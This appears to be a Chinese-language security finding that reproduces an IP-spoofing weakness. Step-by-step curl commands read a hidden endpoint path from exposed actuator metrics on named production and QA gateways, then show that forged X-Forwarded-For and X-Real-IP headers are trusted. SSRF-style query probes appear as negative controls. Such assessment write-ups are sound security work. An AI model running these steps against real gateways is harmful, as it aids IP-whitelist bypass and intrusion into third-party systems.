# 前置条件
- 能直连目标网关 443（HTTPS）；本机走代理时必须 curl --noproxy '*'，
  走代理会得到 000/TLS EOF 假阴性（本环境已证，fact 22341）。
- 无需任何凭据 / Cookie / token。
- 隐藏端点路径不用猜：从 /actuator/metrics/http.server.requests 的 uri tag 直读。
- 已在两个环境复现同链路：生产 gw.gwpg.cc（2026-11-08）与 QA rns-qa-gw.cocokobe.com（2026-11-09）。

# 第 1 步：actuator 指标直读隐藏端点路径（非猜测）
curl -sS --noproxy '*' $GW/actuator/metrics/http.server.requests
→ HTTP/2 200, content-type: application/vnd.spring-boot.actuator.v3+json
availableTags[uri] = ["/", "/**", "/9ded6a5c806611eeadf5424903615b2a/foxvplpjyxhimjsrwgjmumyldjdzhpvo",
                      "/actuator", ..., "/meta/ver", "/webjars/**", "NOT_FOUND", "UNKNOWN"]
展开该 uri tag：COUNT=296829，method=[HEAD,GET]，status=200，exception=none，MAX=5.9e-4s
—— 网关层真实流量最大的具体端点；且该路径不在前端 166 条 url_list 中（metrics 可见、
前端零引用），属非预期暴露的隐藏运维/探针面。

# 第 2 步：零凭据基线（未鉴权确认 + 服务端所见源 IP）
curl -sS --noproxy '*' $GW/9ded6a5c806611eeadf5424903615b2a/foxvplpjyxhimjsrwgjmumyldjdzhpvo
→ HTTP/2 200, content-type: application/json, content-length: 64
  {"body":"83.141.71.57","msg":"成功","code":200,"success":true}    ← socket 源地址

# 第 3 步：代理头信任判定（三组对照，各 1 次，间隔 6s）
curl -sS --noproxy '*' -H 'X-Forwarded-For: 1.2.3.4' <同上URL>
→ HTTP 200 len=59 {"body":"1.2.3.4","msg":"成功","code":200,"success":true}
  ← XFF 被采信，源 IP 判定随头变化
curl -sS --noproxy '*' -H 'X-Real-IP: 5.6.7.8' <同上URL>
→ HTTP 200 len=59 {"body":"5.6.7.8","msg":"成功","code":200,"success":true}
  ← X-Real-IP 独立通道同样被采信
curl -sS --noproxy '*' -H 'Forwarded: for=9.9.9.9' <同上URL>
→ HTTP 200 len=64 {"body":"83.141.71.57",...}
  ← 阴性对照：RFC 7239 Forwarded 不被采信，仍回 socket 源地址，
    证明变化来自特化的 XFF/X-Real-IP 解析链，而非"所有头都会回显"

# 第 4 步：query 阴性对照（排除 server-side request validation/URL 拼接面，各 1 次）
?ip=7.7.7.7 / ?url=http://127.0.0.1:8080/x / ?host=example.com
→ 全部 HTTP 200，body 均为 {"body":"83.141.71.57"}，query 被完全忽略、未触发外发。

# 跨环境复核（QA 网关 rns-qa-gw.cocokobe.com，2026-11-09 03:00-03:18 UTC，零凭据只读 GET）
- 同一隐藏路径（与生产同值，进一步证实路径由部署制品派生而非每环境随机）零凭据：
  GET → HTTP/2 200 len=64 {"body":"83.141.71.57","msg":"成功","code":200,"success":true}
- 注入 X-Forwarded-For: 203.0.113.77 → HTTP/2 200 len=64 {"body":"203.0.113.77","msg":"成功","code":200,"success":true}
  ← XFF 信任在第二环境复现，源 IP 判定同样可任意伪造
- QA 实例未复测 X-Real-IP / Forwarded（生产已证 X-Real-IP 采信、Forwarded 不采信）；
  复用时仍按第 3 步三组对照完整跑。
- QA 业务面整体被拦截（{"code":4044,"msg":"站点已被冻结，无法登录"}），但该探针端点照常可达
  ⇒ 隐藏运维端点独立于业务冻结状态。
- （跨条目引用，本条未复测：生产同端点曾有 PUT 写入 S3 的实测记录，见同族 finding 494/fact 22941。）

# 判据（成立条件）
同一请求仅注入 XFF 或 X-Real-IP，body 中的 IP 即变为注入值 → 服务端解析客户端 IP 时
优先采信客户端可控头，验证者可任意决定「服务端认为自己的源 IP 是什么」。

# 影响判定（诚实定级）
- 已直接证实：IP 解析信任 XFF/X-Real-IP + 端点未鉴权公开可访问 → 源 IP 判定可任意伪造。
- 该原语是 IP 白名单 / 同 IP 频控 / 提现 IP 绑定类控制被绕过的必要条件
  （如支付回调 notify 的 IP 白名单伪造场景）。
- 尚未证实：下游资金接口是否真的用同一套 IP 解析做白名单判定（生产实例受意图硬约束禁止投写载荷；
  QA 实例业务面冻结无法投写验证）。证伪条件：对业务接口注入 XFF 后，若行为与
  服务端日志中的真实源 IP 不一致地无变化，则"下游复用该 IP 解析"不成立，本条影响
  应降为纯信息泄露（QA 单实例单独定级 low）。

# 失败时的常见原因
- 回显恒为真实源 IP：目标未信任 XFF（新版默认收紧 trusted proxies）或探针实现不同。
- 全部请求 000 / TLS EOF：流量走了本机代理，必须 --noproxy '*'。
- 隐藏路径 404：路径由部署制品派生（同族生产/QA 实测同值），但仍必须从当前环境的
  actuator metrics uri tag 直读为准，不要照抄本文路径。
- /actuator 401/404：指标面已关闭，本条不适用。